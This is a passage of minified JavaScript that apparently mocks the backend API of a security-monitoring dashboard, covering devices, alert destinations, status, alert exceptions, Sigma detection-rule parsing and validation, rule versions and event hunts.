y.json(e)}),v.post(`/api/devices`,async({request:e})=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let t=Ze.safeParse(await tc(e));if(!t.success)return Z(400,`Bad Request`,`Invalid body`);let{name:n,address:r,kind:i,timezone:a}=t.data;if(X.some(e=>e.name.toLowerCase()===n.toLowerCase()))return ec(`name`);if(X.some(e=>e.address===r))return ec(`address`);let o=Ys(t.data);return L({actor:M(),action:`device.create`,target:n,details:{address:r,kind:i,timezone:a}}),y.json(o,{status:201})}),v.patch(`/api/devices/:name`,async({params:e,request:t})=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let n=At.safeParse(await tc(t));if(!n.success)return Z(400,`Bad Request`,`Invalid body`);let r=X.find(({name:t})=>t===e.name);if(!r)return Z(404,`Not Found`,`Device not found`);let{address:i,kind:a,timezone:o}=n.data;if(X.some(e=>e!==r&&e.address===i))return ec(`address`);let s={...r,address:i??r.address,kind:a??r.kind,timezone:o??r.timezone};return X=X.map(e=>e===r?s:e),L({actor:M(),action:`device.update`,target:r.name,details:{...n.data}}),y.json(s)}),v.delete(`/api/devices/:name`,({params:e})=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let t=X.find(({name:t})=>t===e.name);if(!t)return Z(404,`Not Found`,`Device not found`);X=X.filter(e=>e!==t);let n=Y.find(({name:e})=>e===t.name);return n?.lastSeenAt===null?Y=Y.filter(e=>e!==n):n?.sources.every(e=>Gs.includes(e))&&Zs(n),L({actor:M(),action:`device.delete`,target:t.name,details:{address:t.address,kind:t.kind}}),new y(null,{status:204})})]}var ic=6e4,ac=60*ic,oc=24*ac,sc=`whsec_${`bW9jaw`.repeat(7)}bQ==`,cc=e=>`01930f6e-8a4b-7c2d-9e1f-de57${e.toString(16).padStart(8,`0`)}`,lc={level:`high`,hours:null,cases:!1,summaryAt:null,summaryOf:`day`,timeZone:`America/Lima`},uc={enabled:!0,language:`es`,dashboardUrl:`https://ambar.example.org`,waiting:0,lastSentAt:null,proven:!1,failingSince:null,error:null,nextAttemptAt:null};function dc(e=Date.now()){let t=t=>new Date(e-t).toISOString(),n={createdAt:t(30*oc),updatedAt:t(30*oc)},r=(e,n,r)=>({id:cc(e),title:n,createdAt:t(r+1e4),sentAt:t(r)}),i=[{...uc,...n,id:cc(1),kind:`slack`,name:`Security channel`,settings:{},host:`hooks.slack.com`,rules:{...lc,cases:!0},lastSentAt:t(12*ic),proven:!0},{...uc,...n,id:cc(2),kind:`telegram`,name:`On call`,settings:{chatId:`-1001234567890`},host:`api.telegram.org`,rules:{...lc,level:`critical`},lastSentAt:t(9*ac),proven:!0},{...uc,...n,id:cc(3),kind:`email`,name:`IT manager`,settings:{host:`smtp.example.org`,port:587,security:`starttls`,username:`ambar@example.org`,from:`ambar@example.org`,to:[`it.manager@example.org`]},host:`smtp.example.org`,rules:{...lc,level:null,summaryAt:`08:00`},lastSentAt:t(6*ac),proven:!0},{...uc,...n,id:cc(4),kind:`webhook`,name:`Tickets`,settings:{},host:`tickets.example.org`,rules:{...lc,level:`medium`,hours:{days:[1,2,3,4,5],from:`09:00`,to:`18:00`,outside:`critical`}},waiting:3,lastSentAt:t(2*ac),proven:!0,failingSince:t(50*ic),error:{code:`failing`,status:503,at:t(4*ic)},nextAttemptAt:t(-16*ic)}],[a,o,s,c]=i.map(({id:e})=>e);return{destinations:i,messages:[[a??``,[r(11,`Alerta alta en web-02`,12*ic),r(12,`admin dejó a ana.torres a cargo del caso 2`,3*ac),r(13,`5 alertas nuevas, 1 de ellas crítica`,9*ac)]],[o??``,[r(21,`Alerta crítica en bastion-01`,9*ac)]],[s??``,[r(31,`Las últimas 24 horas`,6*ac)]],[c??``,[{...r(41,`2 alertas nuevas`,50*ic),sentAt:null},r(42,`Alerta media en web-01`,2*ac)]]]}}var fc,pc=0,mc=1e3;function Q(){if(fc===void 0){let{destinations:e,messages:t}=dc();fc={destinations:e,messages:new Map(t)}}return fc}var hc=()=>Q().destinations,gc=(e,t,n)=>L({actor:M(),action:e,target:t,details:n}),_c=e=>T(409,`Conflict`,`The destination cannot be so`,[{path:e,message:e}]),vc=(e,t)=>Q().destinations.some(n=>n.id!==t&&n.name.toLowerCase()===e.toLowerCase());function yc(e){let t=_.safeParse(e);return t.success?Q().destinations.find(({id:e})=>e===t.data.id)??T(404,`Not Found`,`Destination not found`):E(t.error)}function bc(e){let{destinations:t}=Q(),n=t.filter(({id:t})=>t!==e.id);Q().destinations=[...n,e].toSorted((e,t)=>e.name.localeCompare(t.name))}var xc=(e,t,n)=>`host`in t?String(t.host):e===`telegram`?`api.telegram.org`:`url`in n?new URL(String(n.url)).host:``;function Sc(){return[v.get(`/api/destinations`,()=>j()?y.json({items:Q().destinations,unreadable:pc}):T(401,`Unauthorized`,`Sign in to continue`)),v.post(`/api/destinations`,async({request:e})=>{let t=Ft.safeParse(await O(e));if(!t.success)return E(t.error);let{credentials:n,...r}=t.data;if(Q().destinations.length>=20)return _c(`too-many`);if(vc(r.name))return _c(`name-taken`);mc+=1;let i=new Date().toISOString(),a={...uc,...r,id:cc(mc),host:xc(r.kind,r.settings,n),createdAt:i,updatedAt:i};bc(a),gc(`destination.create`,a.id,{kind:r.kind,name:r.name});let o=r.kind===`webhook`?sc:null;return y.json({destination:a,signingSecret:o},{status:201})}),v.patch(`/api/destinations/:id`,async({params:e,request:t})=>{let n=yc(e);if(n instanceof y)return n;let r=d.safeParse(await O(t));if(!r.success)return E(r.error);let{credentials:i,...a}=r.data;if(a.kind!==n.kind)return _c(`other-kind`);if(a.name!==void 0&&vc(a.name,n.id))return _c(`name-taken`);let o=a.settings??n.settings,s={...n,...Object.fromEntries(Object.entries(a).filter(([,e])=>e!==void 0)),settings:o,host:xc(n.kind,o,i??{})||n.host,proven:n.proven&&i===void 0&&o===n.settings,failingSince:null,error:null,nextAttemptAt:null,updatedAt:new Date().toISOString()};return bc(s.enabled?s:{...s,waiting:0}),gc(`destination.update`,n.id,{kind:n.kind,name:s.name}),y.json({destination:s,signingSecret:null})}),v.delete(`/api/destinations/:id`,({params:e})=>{let t=yc(e);return t instanceof y?t:(Q().destinations=Q().destinations.filter(({id:e})=>e!==t.id),gc(`destination.delete`,t.id,{kind:t.kind,name:t.name}),new y(null,{status:204}))}),v.post(`/api/destinations/:id/test`,({params:e})=>{let t=yc(e);if(t instanceof y)return t;let n=t.error;return bc(n===null?{...t,proven:!0,failingSince:null,error:null,nextAttemptAt:null}:{...t,failingSince:t.failingSince??new Date().toISOString(),error:n}),gc(`destination.test`,t.id,{name:t.name,ok:n===null}),y.json({ok:n===null,error:n})}),v.get(`/api/destinations/:id/messages`,({params:e})=>{let t=yc(e);if(t instanceof y)return t;let n=Q().messages.get(t.id)??[];return y.json({items:n})})]}var Cc=6e4,wc=1440*Cc,Tc=1e9,Ec={free:171*Tc,total:250*Tc,daysLeft:null},Dc=null,Oc=Ec,kc=!0,Ac=[`unreachable`,`busy`,`failing`];function jc(){let e=$s().filter(({status:e})=>e===`silent`).length,t=zo().filter(({status:e})=>e===`failing`),n=hc().filter(e=>e.enabled&&e.failingSince!==null&&!(e.proven&&Ac.includes(e.error?.code??``)));return[...e>0?[{code:`hosts_silent`,hosts:e}]:[],...t.length>0?[{code:`connectors_failing`,names:t.map(({name:e})=>e)}]:[],...n.length>0?[{code:`notices_stuck`,names:n.map(({name:e})=>e)}]:[]]}function Mc(e){return Array.from({length:30},(t,n)=>{let r=29-n;return{day:new Date(e-r*wc).toISOString().slice(0,10),bytes:Math.round((4.9-r*.094+.02*Math.sin(n))*Tc)}})}function Nc(e){let t=Date.now(),n=10*Cc,r=t-1440*Cc,i=new Map;for(let{ts:a}of e.events){let e=Date.parse(a);if(e<=r||e>t)continue;let o=Math.floor(e/n)*n;i.set(o,(i.get(o)??0)+1)}let a=[...i.values()].reduce((e,t)=>e+t,0);return{at:new Date(t).toISOString(),version:`0.4.3`,startedAt:new Date(t-12*wc-300*Cc).toISOString(),problems:[...Dc??jc()],ingest:{perMinute:a/1440,events:a,rejected:3,lastAt:new Date(t-Cc).toISOString()},detection:{rules:e.rules.filter(({enabled:e})=>e).length,delayMs:14200,windowMs:1e4,busy:.03,waiting:4},database:{bytes:4.9*Tc,perDay:94e6,keepDays:90,keepBytes:null},disk:Oc,copy:kc?{at:new Date(t-300*Cc).toISOString(),events:172e5,bytes:.31*Tc}:null,memory:312e6,hours:[...i].sort(([e],[t])=>e-t).map(([e,t],n)=>({at:new Date(e).toISOString(),events:t,delayMs:11e3+n*1700%4300})),days:Mc(t),steps:{host:!0,notices:hc().some(({enabled:e,proven:t})=>e&&t),noticesAdded:hc().some(({enabled:e})=>e),retention:!0,people:wi().length>1}}}function Pc(e){return[v.get(`/api/status`,()=>y.json(Nc(e())))]}var Fc=864e5,$=e=>new Date(Date.now()+e*Fc).toISOString(),Ic=e=>`01a1c0de-0000-7000-8000-${e.toString(16).padStart(12,`0`)}`,Lc=`b7b1255e-2d9d-4c62-ae0f-b373fd8a9212`,Rc,zc=10,Bc=()=>[{id:Ic(1),ruleId:null,ruleTitle:null,conditions:[{field:`source.ip`,kind:`network`,values:[`10.20.0.0/28`]}],reason:`Escáner de vulnerabilidades de la oficina: corre cada lunes.`,createdBy:k,createdAt:$(-27),until:$(3),state:`active`,endedBy:null,endedAt:null,leftOut:1204,lastLeftOut:$(-.2)},{id:Ic(2),ruleId:Lc,ruleTitle:null,conditions:[{field:`user.name`,kind:`is`,values:[`practicante`]},{field:`sudo.command`,kind:`starts`,values:[`/usr/bin/apt `]}],reason:`Prácticas de administración de sistemas, hasta que acabe el ciclo.`,createdBy:k,createdAt:$(-10),until:$(80),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null},{id:Ic(3),ruleId:Lc,ruleTitle:null,conditions:[{field:`host.name`,kind:`is`,values:[`db-01`,`db-02`]}],reason:$r(`Mudanza de las bases de datos.`,w.img),createdBy:`ana`,createdAt:$(-60),until:$(30),state:`ended`,endedBy:k,endedAt:$(-20),leftOut:1,lastLeftOut:$(-21)}],Vc=()=>Rc??=Bc(),Hc=e=>e.split(`.`).reduce((e,t)=>e*256+Number(t),0);function Uc(e,t){let[n=``,r=`32`]=t.split(`/`),i=2**(32-Number(r));return Math.floor(Hc(e)/i)===Math.floor(Hc(n)/i)}function Wc({field:e,kind:t,values:n},r){let i=r.get(e.toLowerCase());return i!==void 0&&n.some(e=>{let n=e.toLowerCase();switch(t){case`is`:return i===n;case`starts`:return i.startsWith(n);case`ends`:return i.endsWith(n);case`contains`:return i.includes(n);case`network`:return Uc(i,n)}})}function Gc(e,t){if(t.ruleType===`correlation`){let e=(t.groupKey??``).split(`,`).map(e=>e.split(`=`));return[new Map(e.map(([e=``,t=``])=>[e,t.toLowerCase()]))]}let n=new Set(e.alertEvents.get(t.id));return e.events.filter(e=>n.has(e.id)).map(({fields:e,host:t,user:n,srcIp:r})=>new Map(Object.entries({"host.name":t,"user.name":n,"source.ip":r,...e}).map(([e,t])=>[e.toLowerCase(),String(t).toLowerCase()])))}function Kc(e,{ruleId:t,conditions:n,alertId:r}){let i=e.alerts.filter(e=>e.ruleType!==`system`&&(t===null||e.ruleId===t)&&e.lastSeen>=$(-30)),a=t=>Gc(e,t).length,o=i.filter(t=>{let r=Gc(e,t);return r.length>0&&r.every(e=>n.every(t=>Wc(t,e)))}),s=e=>e.ruleType===`correlation`||e.count<=a(e),c=o.filter(s),l=o.filter(e=>!s(e)),u=i.find(e=>e.id===r&&e.status!==`closed`),d=o.filter(e=>e.status!==`closed`&&(e===u||s(e)));return{reach:{alerts:i.length,looked:i.length,covered:c.length,partly:{alerts:l.length,events:l.reduce((e,{count:t})=>e+t,0),kept:l.reduce((e,t)=>e+a(t),0)},own:u===void 0?null:o.includes(u),open:d.length},open:d}}function qc(e,t){let n=new Map;for(let r of e)n.set(t(r),[...n.get(t(r))??[],r]);return n}function Jc(e,t){let n=e.alerts.filter(e=>e.ruleType!==`system`&&e.lastSeen>=$(-t)),r=[...qc(n,e=>e.ruleId)].filter(([,e])=>e.length>1).map(([t,n])=>{let r=e.rules.find(e=>e.id===t),i=Vc().filter(e=>e.ruleId===t&&e.state===`active`),a=[`host`,`user`,`ip`].flatMap(e=>{let[t]=[...qc(n.flatMap(t=>t.entities[`${e}s`]),e=>e)].map(([e,t])=>[e,t.length]).sort((e,t)=>t[1]-e[1]);return t&&t[1]*2>n.length?[{what:e,value:t[0],alerts:t[1]}]:[]}),o=n.filter(e=>e.status===`closed`);return{id:t,title:n[0]?.ruleTitle??``,type:n[0]?.ruleType===`correlation`?`correlation`:`sigma`,level:r?.level??null,enabled:r?.enabled??!1,alerts:n.length,matches:n.reduce((e,t)=>e+t.count,0),closed:o.length,harmless:o.filter(e=>e.resolution!==`true_positive`).length,often:a.sort((e,t)=>t.alerts-e.alerts),exceptions:i.length,leftOut:i.reduce((e,t)=>e+t.leftOut,0)}});return r.sort((e,t)=>t.alerts-e.alerts||t.matches-e.matches||(e.id<t.id?-1:1)),{days:t,from:$(-t),alerts:n.length,rules:r.slice(0,10)}}function Yc(e){let t=t=>e().rules.find(e=>e.id===t)?.title??null,n=e=>({...e,ruleTitle:t(e.ruleId)}),r=e=>{let t=_.safeParse(e);return Vc().find(e=>e.id===t.data?.id)},i=()=>T(404,`Not Found`,`Exception not found`);return[v.get(`/api/exceptions`,({request:e})=>{let t=Ot.safeParse(D(e));if(!t.success)return E(t.error);let{ruleId:r,state:i}=t.data,a=Vc().filter(e=>e.state===`active`==(i===`active`)).filter(e=>r===void 0||e.ruleId===null||e.ruleId===r).sort((e,t)=>e.until<t.until?-1:1);return y.json({items:a.map(n)})}),v.post(`/api/exceptions/reach`,async({request:t})=>{let n=wt.safeParse(await O(t));return n.success?y.json(Kc(e(),n.data).reach):E(n.error)}),v.post(`/api/exceptions`,async({request:r})=>{let i=St.safeParse(await O(r));if(!i.success)return E(i.error);let{ruleId:a,conditions:o,reason:s,days:c,closeOpen:l}=i.data,u=l?Kc(e(),i.data).open:[];for(let e of u)e.status=`closed`,e.resolution=`false_positive`,e.note??=s;let d={id:Ic(zc+=1),ruleId:a,ruleTitle:null,conditions:o,reason:s,createdBy:M(),createdAt:$(0),until:$(c),state:`active`,endedBy:null,endedAt:null,leftOut:0,lastLeftOut:null};return Vc().push(d),L({actor:M(),action:`exception.create`,target:d.id,details:{rule:t(a),reason:s,until:d.until}}),y.json({exception:n(d),closed:u.length},{status:201})}),v.patch(`/api/exceptions/:id`,async({params:e,request:t})=>{let a=ht.safeParse(await O(t));if(!a.success)return E(a.error);let o=r(e);return o?o.state===`ended`?T(409,`Conflict`,`This exception was ended`):(o.reason=a.data.reason??o.reason,a.data.days!==void 0&&(o.until=$(a.data.days),o.state=`active`),y.json(n(o))):i()}),v.post(`/api/exceptions/:id/end`,({params:e})=>{let t=r(e);return t?(t.state!==`ended`&&(t.state=`ended`,t.endedBy=M(),t.endedAt=$(0)),y.json(n(t))):i()}),v.get(`/api/noise`,({request:t})=>{let n=Ge.safeParse(D(t));return n.success?y.json(Jc(e(),n.data.days)):E(n.error)})]}var Xc=new Map;function Zc(e){let t=Xc.get(e),[n]=t??[],r=t?.at(-1);return n===void 0||r===void 0||n.source===null?null:{version:n.version,createdBy:r.writtenBy,createdAt:r.writtenAt,changedBy:n.writtenBy,changedAt:n.writtenAt}}var Qc=/^([a-z_-]+):\s*(.*)$/i,$c=new Set([`title`,`id`,`name`,`related`,`status`,`description`,`references`,`author`,`date`,`modified`,`tags`,`logsource`,`detection`,`correlation`,`falsepositives`,`level`,`license`]),el=e=>e.trim().replace(/^(['"])(.*)\1$/,`$2`);function tl(e){let t={tops:new Map,under:new Map,selections:new Map,condition:null},n=``;for(let[r,i]of e.split(`
`).entries()){let e=r+1;if(/^\s*(#.*)?$/.test(i))continue;let[,a,o=``]=Qc.exec(i)??[];a===void 0?t.under.set(n,[...t.under.get(n)??[],{text:i,line:e}]):(n=a,t.tops.set(a,{value:el(o),line:e}))}let r=[];for(let{text:e,line:n}of t.under.get(`detection`)??[]){let[,i=``,a=``]=/^\s*([^:]+?):(?:\s+(.*))?$/.exec(e)??[];/^\s*- /.test(e)?r.at(-1)?.values.push(el(e.replace(/^\s*- /,``))):i===`condition`?t.condition={text:a,line:n}:/^\s{4}\S/.test(e)?t.selections.set(i,r=[]):r.push({key:i,values:a===``?[]:[el(a)]})}return t}var nl=e=>e.split(/[\s()]+/).filter(e=>!/^(and|or|not|of|them|all|\d*)$/i.test(e));function rl(e,t,n){let r=[],i=(e,t,n={})=>r.push({severity:e,code:t,detail:null,suggestion:null,line:null,...n}),{tops:a,selections:o,condition:s}=e;for(let[e,{line:t}]of a)$c.has(e)||i(`warning`,`key`,{detail:e,line:t});let c=a.has(`correlation`),l=c?[]:[`logsource`,`detection`];for(let t of[`title`,`id`,...l,`level`]){let n=a.get(t);(n===void 0||n.value===``&&!e.under.has(t))&&i(`error`,`missing`,{detail:t,line:n?.line??null})}let u=a.get(`level`);if(u?.value&&!_e.safeParse(u.value).success){let e=ae.find(e=>e[0]===u.value[0])??null;i(`error`,`level`,{detail:u.value,suggestion:e,line:u.line})}let d=a.get(`id`);if(d?.value){let{value:e,line:r}=d,a=n.find(n=>n.id===e&&n.id!==t);t!==void 0&&e!==t?i(`error`,`id-changed`,{detail:t,line:r}):a&&i(`error`,`id-taken`,{detail:a.title,line:r})}if(!c&&a.has(`detection`)){s===null&&i(`error`,`missing`,{detail:`condition`});for(let e of nl(s?.text??``))e.includes(`*`)||o.has(e)||i(`error`,`condition-name`,{detail:e,line:s?.line??null})}return r.sort((e,t)=>(e.line??1/0)-(t.line??1/0))}function il(e,{attack:t}){let n=t=>e.tops.get(t)?.value||null,r=t=>(e.under.get(t)??[]).map(({text:e})=>el(e.replace(/^\s*- /,``))),i=Object.fromEntries((e.under.get(`logsource`)??[]).map(({text:e})=>e.split(`:`).map(e=>e.trim()))),a=oe(r(`tags`)),o=n(`id`)??``,s=r(`references`).find(e=>e.startsWith(`https://github.com/SigmaHQ/`));return{id:o,name:n(`name`),title:n(`title`)??``,description:n(`description`),type:e.tops.has(`correlation`)?`correlation`:`sigma`,level:_e.catch(`medium`).parse(n(`level`)),status:`experimental`,author:n(`author`),references:r(`references`),date:n(`date`),modified:n(`modified`),tags:r(`tags`),techniques:a,tactics:t.tacticsFor(a),logsource:e.tops.has(`correlation`)?null:i,falsepositives:r(`falsepositives`),origin:`own`,path:`rules/own/${o}.yml`,url:s??null,license:s===void 0?null:`DRL-1.1`,supported:!0,unsupportedReason:null,buildingBlock:!1,enabled:!1}}var al=(e,t)=>t.logsources.some(t=>[`product`,`category`,`service`].every(n=>e.logsource?.[n]===void 0||e.logsource[n]===t[n]));function ol(e,t,n){let r=tl(t),i=rl(r,n,e.rules),a=il(r,e),o=e.events.filter(e=>al(a,e)).slice(0,50),s=new Set(o.flatMap(({fields:e})=>Object.keys(e))),c=ha(a)||a.type===`sigma`&&o.length===0,l=(r.under.get(`correlation`)??[]).map(({text:e})=>el(e.replace(/^\s*- /,``))),{product:u}=a.logsource??{},d=u===`windows`?`windows_sysmon`:`linux_logs`;return{problems:i,rule:i.some(({severity:e})=>e===`error`)?null:a,logs:a.type===`sigma`?{arrive:!c,feeds:c?[d]:[]}:null,silences:e.rules.filter(e=>l.includes(e.id)||e.name&&l.includes(e.name)).map(({id:e,title:t})=>({id:e,title:t})),fields:[...s].sort()}}function sl(e,{key:t,values:n}){let r=e.toLowerCase();return n.some(e=>{let n=e.toLowerCase();return t.includes(`|contains`)?r.includes(n):t.includes(`|startswith`)?r.startsWith(n):t.includes(`|endswith`)?r.endsWith(n):r===n})}function cl(e,t,n){let r=new Map(Object.entries(n.fields).map(([e,t])=>[e.toLowerCase(),String(t)])),i=[...e.selections].map(([t,n])=>{let i=n.map(e=>{let t=r.get((e.key.split(`|`)[0]??``).toLowerCase())??null;return{key:e.key,matched:t!==null&&sl(t,e),said:t}}),a=RegExp(`\\bnot\\s+(\\d+ of )?${t}\\b`).test(e.condition?.text??``);return{name:t,matched:i.every(({matched:e})=>e),leavesOut:a,items:i}}),a=!al(t,n);return{event:n,matched:!a&&i.every(e=>e.matched!==e.leavesOut),otherLogs:a,parts:a?[]:i}}function ll(e,t,n){let r=e.events.map(e=>cl(t,n,e)).filter(({otherLogs:e})=>!e),i=r.filter(({matched:e})=>e),a=({parts:e})=>e.flatMap(({items:e})=>e).filter(({matched:e})=>e).length,[o]=r.toSorted((e,t)=>a(t)-a(e)),s=o===void 0?[]:[o];return{hours:168,matched:i.length,times:i.slice(0,5).map(({event:e})=>e.ts),examples:i.length>0?i.slice(0,5):s}}var ul={en:[`Say in a few words what it detects`,`What it looks for and why it matters`],es:[`Di en pocas palabras qué detecta`,`Qué busca y por qué importa`]};function dl(e,t={product:`linux`,service:`sshd`},n=[[`event.outcome`,`failure`]]){let[r,i]=ul[e];return[`# ${r}`,`title: `,`id: ${Qt()}`,`status: experimental`,`# ${i}`,`description: `,`author: ${M()}`,`date: ${new Date().toISOString().slice(0,10)}`,`logsource:`,...Object.entries(t).map(([e,t])=>`    ${e}: ${String(t)}`),`detection:`,`    selection:`,...n.map(([e,t])=>`        ${e}: '${String(t).replaceAll(`'`,`''`)}'`),`    condition: selection`,`level: medium`,``].join(`
`)}var fl=(e,{id:t,title:n,url:r})=>e.replace(/^title:.*$/m,`title: ${n} (copy)`).replace(/^id:.*$/m,`id: ${Qt()}\nrelated:\n    - id: ${t}\n      type: derived`).replace(/^references:$/m,r===null?`references:`:`license: DRL-1.1\nreferences:\n    - ${r}`),pl=(e,t)=>T(409,`Conflict`,`The rule was not changed`,t.map(t=>({path:e,message:t})));function ml(e,t,n,r){let i=il(tl(t),e),a=Xc.get(i.id)??[],o=e.rules.find(({id:e})=>e===i.id),s={...i,enabled:o?.enabled??!1};e.rules=[...e.rules.filter(({id:e})=>e!==s.id),s].sort(ri),e.ruleSources.set(s.id,t);let c=(a[0]?.version??0)+1;return Xc.set(s.id,[{version:c,source:t,writtenBy:n,writtenAt:r},...a]),s}function hl(e,t,{by:n=M(),at:r=new Date().toISOString()}={}){return ml(e,t,n,r)}function gl(e){let t=({id:t,name:n})=>{let r=e();return r.rules.filter(e=>e.origin===`own`&&e.type===`correlation`&&e.id!==t).filter(e=>{let i=r.ruleSources.get(e.id)??``;return i.includes(t)||n!==null&&i.includes(n)}).map(({title:e})=>e)},r=({problems:e})=>e.filter(({severity:e})=>e===`error`).map(({code:e,detail:t})=>({path:`source`,message:`${e} (${t??``})`}));function i(t,n){let r=De.safeParse(t);if(!r.success)return E(r.error);let i=e().rules.find(({id:e})=>e===r.data.id);if(!i)return T(404,`Not Found`,`Rule not found`);let a=Zc(i.id);return a===null?pl(`not-own`,[`not one of the dashboard`]):n(i,a)}let a=(e,t)=>L({actor:M(),action:e,target:t.id,details:{title:t.title}});return[v.get(`/api/rules/new`,({request:t})=>{let n=pt.safeParse(D(t));if(!n.success)return E(n.error);let{from:r,event:i,language:a}=n.data,o=e();if(r!==void 0){let e=o.rules.find(({id:e})=>e===r),t=o.ruleSources.get(r);return!e||t===void 0?T(404,`Not Found`,`Rule not found`):y.json({source:fl(t,e)})}if(i===void 0)return y.json({source:dl(a)});let s=o.events.find(({id:e})=>e===i);if(!s)return T(404,`Not Found`,`Event not found`);let c=Object.entries(s.fields).filter(([,e])=>e!==null);return y.json({source:dl(a,s.logsources[0],c.slice(0,3))})}),v.post(`/api/rules/check`,async({request:t})=>{let n=Je.safeParse(await O(t));return n.success?y.json(ol(e(),n.data.source,n.data.id)):E(n.error)}),v.post(`/api/rules/try`,async({request:t})=>{let n=tt.safeParse(await O(t));if(!n.success)return E(n.error);let i=e(),{source:a,id:o,with:s}=n.data,c=r(ol(i,a,o));if(c.some(({message:e})=>e!==`missing (title)`))return T(400,`Bad Request`,`The rule cannot run`,c);let l=tl(a),u=il(l,i);if(s.kind===`recent`)return y.json(ll(i,l,u));if(s.kind===`line`)return T(400,`Bad Request`,`The line cannot be read`,[{path:`with.text`,message:`not a syslog line`}]);let d=i.events.find(e=>e.id===s.id);if(!d)return T(404,`Not Found`,`Event not found`);let f=cl(l,u,d),p=+!!f.matched;return y.json({hours:null,matched:p,times:[],examples:[f]})}),v.post(`/api/rules`,async({request:t})=>{let i=n.safeParse(await O(t));if(!i.success)return E(i.error);let o=r(ol(e(),i.data.source));if(o.length>0)return T(400,`Bad Request`,`The rule cannot run`,o);let s=hl(e(),i.data.source);return a(`rule.create`,s),y.json(s,{status:201})}),v.put(`/api/rules/:id`,async({params:t,request:n})=>{let o=ve.safeParse(await O(n));if(!o.success)return E(o.error);let{source:s,version:c}=o.data;return i(t,(t,n)=>{if(n.version!==c)return pl(`changed`,[`somebody changed it`]);let i=r(ol(e(),s,t.id));if(i.length>0)return T(400,`Bad Request`,`The rule cannot run`,i);if(s===e().ruleSources.get(t.id))return y.json(t);let o=hl(e(),s);return a(`rule.edit`,o),y.json(o)})}),v.delete(`/api/rules/:id`,({params:n})=>i(n,(n,r)=>{let i=t(n);if(i.length>0)return pl(`breaks`,i);let o=e();o.rules=o.rules.filter(({id:e})=>e!==n.id),o.ruleSources.delete(n.id);let s=new Date().toISOString(),c={version:r.version+1,source:null,writtenBy:M()};return Xc.set(n.id,[{...c,writtenAt:s},...Xc.get(n.id)??[]]),a(`rule.delete`,n),new y(null,{status:204})})),v.get(`/api/rules/:id/versions`,({params:e})=>i(e,e=>y.json({items:Xc.get(e.id)??[]})))]}var _l=new Map;function vl(e,t,n,r){let i=new Map(e.events.map(e=>[e.id,e])),a=e.alerts.filter(e=>e.ruleId===t.id),o=a.flatMap(({id:t})=>e.alertEvents.get(t)??[]).flatMap(e=>i.get(e)??[]).filter(({ts:e})=>e>=n.from&&Date.parse(e)<=r).sort((e,t)=>e.ts<t.ts?1:-1),s=new Map,c=Yt[n.bucket],l=n.utcOffset*6e4;for(let{ts:e}of o){let t=Math.floor((Date.parse(e)+l)/c)*c-l;s.set(t,(s.get(t)??0)+1)}let u=r>=Date.parse(n.to);return{...n,state:u?`done`:`running`,doneTo:new Date(r).toISOString(),events:o.length*3,matches:o.length,alerts:o.length===0?0:a.length,firstMatch:o.at(-1)?.ts??null,lastMatch:o[0]?.ts??null,overTime:[...s].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t})),found:o.slice(0,50).map(e=>({t:e.ts,silentSince:null,events:1,event:e})),endedAt:u?new Date().toISOString():null}}var yl=({from:e,to:t,utcOffset:n})=>({from:new Date(e).toISOString(),to:new Date(t).toISOString(),state:`running`,doneTo:new Date(e).toISOString(),events:0,matches:0,alerts:0,leftOut:0,firstMatch:null,lastMatch:null,bucket:Date.parse(t)-Date.parse(e)>3*Yt[`1d`]?`1d`:`1h`,utcOffset:n,overTime:[],found:[],startedBy:M(),startedAt:new Date().toISOString(),endedAt:null});function bl(e){function t(t){let n=De.safeParse(t);return n.success?e().rules.find(({id:e})=>e===n.data.id)??T(404,`Not Found`,`Rule not found`):E(n.error)}let n=e=>({hunt:_l.get(e.id)??null}),i=(e,{id:t,title:n})=>L({actor:M(),action:e,target:t,details:{title:n}});return[v.get(`/api/rules/:id/hunt`,({params:r})=>{let i=t(r);if(i instanceof y)return i;let a=_l.get(i.id);if(a?.state===`running`){let[t,n,r]=[a.from,a.to,a.doneTo].map(e=>Date.parse(e)),o=Math.min(n??0,(r??0)+((n??0)-(t??0))/4);_l.set(i.id,vl(e(),i,a,o))}return y.json(n(i))}),v.post(`/api/rules/:id/hunt`,async({params:e,request:a})=>{let o=t(e);if(o instanceof y)return o;let s=r.safeParse(await O(a));return s.success?o.supported?[..._l.values()].some(({state:e})=>e===`running`)?T(409,`Conflict`,`Another hunt is running`):(_l.set(o.id,yl(s.data)),i(`hunt.start`,o),y.json(n(o),{status:201})):T(409,`Conflict`,`The engine cannot run this rule`):E(s.error)}),v.post(`/api/rules/:id/hunt/stop`,({params:e})=>{let r=t(e);if(r instanceof y)return r;let a=_l.get(r.id);return a?.state===`running`&&(_l.set(r.id,{...a,state:`stopped`,endedAt:new Date().toISOString()}),i(`hunt.stop`,r)),y.json(n(r))})]}async function xl(e,t){let n=new URL(`/api/rules/${e}/playbook?lang=${t}`,window.location.origin),r=await window.fetch(n);return r.ok?ke.parse(await r.json()).playbook:null}var Sl=864e5;async function Cl(e,t){let n=await xl(e,t);return n&&{text:n.summary,byAi:!0}}var wl=e=>{let t=new Map;for(let n of e)t.set(n.ruleId,[...t.get(n.ruleId)??[],n]);return[...t.values()].toSorted((e,t)=>Tl(t)-Tl(e)||t.length-e.length)},Tl=e=>Math.max(...e.map(({level:e})=>Jt(e))),El=e=>ae[Tl(e)-1]??`informational`;function Dl(e,t){let n=new Set(t.flatMap(({id:t})=>e.alertEvents.get(t)??[]));return e.events.filter(({id:e})=>n.has(e)).toSorted((e,t)=>Date.parse(e.ts)-Date.parse(t.ts))}var Ol=e=>e.map(e=>`${JSON.stringify({...e,streamId:null})}\n`).join(``);async function kl(e){let t=new TextEncoder().encode(Ol(e)),n=[...new Uint8Array(await crypto.subtle.digest(`SHA-256`,t))].map(e=>e.toString(16).padStart(2,`0`)).join(``);return{events:e.length,bytes:t.length,sha256:n,missing:0}}async function Al(e,t,n){let r=Do(e,t);if(r===void 0)return;let{alerts:i,entries:a}=r,o=wl(i),c=await Promise.all(o.slice(0,20).map(async t=>{let[r]=t;if(r===void 0)return[];let 